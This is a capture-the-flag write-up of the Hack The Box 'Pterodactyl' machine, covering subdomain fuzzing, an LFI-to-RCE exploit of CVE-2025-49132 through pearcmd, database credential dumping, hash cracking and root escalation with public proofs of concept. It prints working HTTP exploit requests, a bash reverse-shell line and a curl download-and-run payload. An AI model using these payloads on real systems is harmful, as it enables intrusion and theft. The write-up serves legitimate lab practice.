# Pterodactyl

> Imported from `/mnt/hgfs/CTF/HTB/Pterodactyl.pdf`
> Category: `web`

## Page 1

Recon

On the server we only have port 80 and 22 opened for HTTP and SSH


  Open 10.xx.xx.xx:22
  Open 10.xx.xx.xx:80


Now we brute for subdomain


  $ ffuf -w /usr/share/wordlists/seclists/Discovery/Web-Content/big.txt -u
  http://pterodactyl.htb/ -H "Host: FUZZ.pterodactyl.htb" -fw 3

          /'___\ /'___\            /'___\
         /\ \__/ /\ \__/ __ __ /\ \__/
         \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
          \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
           \ \_\   \ \_\ \ \____/ \ \_\
            \/_/    \/_/ \/___/      \/_/

         v2.1.0-dev
  ________________________________________________

   :: Method           : GET
   :: URL              : http://pterodactyl.htb/
   :: Wordlist         : FUZZ: /usr/share/wordlists/seclists/Discovery/Web-
  Content/big.txt
   :: Header           : Host: FUZZ.pterodactyl.htb
   :: Follow redirects : false
   :: Calibration      : false
   :: Timeout          : 10
   :: Threads          : 40
   :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
   :: Filter           : Response words: 3
  ________________________________________________

  panel                   [Status: 200, Size: 1897, Words: 490, Lines: 36,
  Duration: 483ms]
  :: Progress: [20481/20481] :: Job [1/1] :: 522 req/sec :: Duration: [0:00:30]
  :: Errors: 0 ::

## Page 2

And we found panel.pterodactyl.htb


Upon viewing phpinfo.php , we can see PEAR is included in the config




User flag

Searching for CVE of pterodactyl, we can see this one that allows LFI and even RCE: CVE-
2025-49132


We're going to work around this CVE, with the host panel.pterodactyl.htb


Based on the CVE, we can craft the RCE based on this guide:
 https://deepreview.app/challenges/CVE-2025-49132-Pterodactyl/solution
(login needed)


First up, make a script that will host the revshell script so it makes stuff easier, and run a local
Python http server:

## Page 3

$ cat rev.sh
  bash -i >& /dev/tcp/10.xx.xx.xx/4444 0>&1

  $ python3 -m http.server 8081


And we craft a PHP script file to run shell command, download the file:


  GET /locales/locale.json?+config-
  create+/&locale=../../../../../../usr/share/php/PEAR&namespace=pearcmd&<?
  =system('curl${IFS}10.xx.xx.xx/rev.sh${IFS}-o${IFS}/tmp/rev.sh')?
  >+/tmp/john.php HTTP/1.1


  This script will help downloading the helper script for reverse shell rev.sh to /tmp/rev.sh


Now we execute the script


  GET /locales/locale.json?locale=../../../../../tmp&namespace=john


And you should get 500 ISE, if everything went right:

## Page 4

And now, do the same thing, but we execute the revshell


  $ nc -lvnp 4444


  GET /locales/locale.json?+config-
  create+/&locale=../../../../../../usr/share/php/PEAR&namespace=pearcmd&<?
  =system('sh${IFS}/tmp/rev.sh')?>+/tmp/john.php HTTP/1.1


  GET /locales/locale.json?locale=../../../../../tmp&namespace=john

## Page 5

And we're in the server, let's grab the user flag really quick first


  $ cat /home/phileasfogg3/user.txt
  <SNIP>


Root flag

Running env as user wwwrun in the current revshell, we got these fields:


  DB_HOST=127.0.0.1
  DB_PORT=3306
  DB_PASSWORD=PteraPanel
  DB_DATABASE=panel
  DB_USERNAME=pterodactyl


With these stuff, let's dump every field from the database


  $ mysql -h 127.0.0.1 -u pterodactyl -p'PteraPanel' --batch --skip-column-names
  -e "SELECT id,username,email,root_admin,password FROM panel.users";"




  (choped off for some reason)

## Page 6

And now, we bruteforce the hash with hashcat (mode 3200)




And we login as phileasfogg3


  ssh phileasfogg3@10.xx.xx.xx




Checking the os-release , we can see it's maybe vulnerable to CVE-2025-6018 and CVE-
2025-6019

Breaching


  sorry for the shitty structure, it's 7am rn


First up, we'll work with 6018 with this POC
https://github.com/dreysanox/CVE-2025-6018_Poc/blob/main/poc2025-6018.py

## Page 7

And now we have an allow_active session, let's keep going :)


For the second CVE, we're going to use this POC
https://github.com/guinea-offensive-security/CVE-2025-6019/blob/main/exploit.sh


First up, we install the utils on the host machine


  $ sudo apt install xfs-utils

## Page 8

And we generate an xfs.image file




Now we transfer it to the server via SFTP:




We need to tweak the script a little bit (remove mkfs.xfs dependency) and set alias for
mkfs.xfs


  -     local deps=("dd" "mount" "mkfs.xfs" "umount" "udisksctl" "gdbus"
  "killall" "grep" "chmod" "cp")

## Page 9

+     local deps=("dd" "mount" "umount" "udisksctl" "gdbus" "killall" "grep"
  "chmod" "cp")


Transfer the file to the server however you want to, then set an alias for mkfs.xfs


  $ alias mkfs.xfs="/sbin/mkfs.xfs"


Run the script and we're done
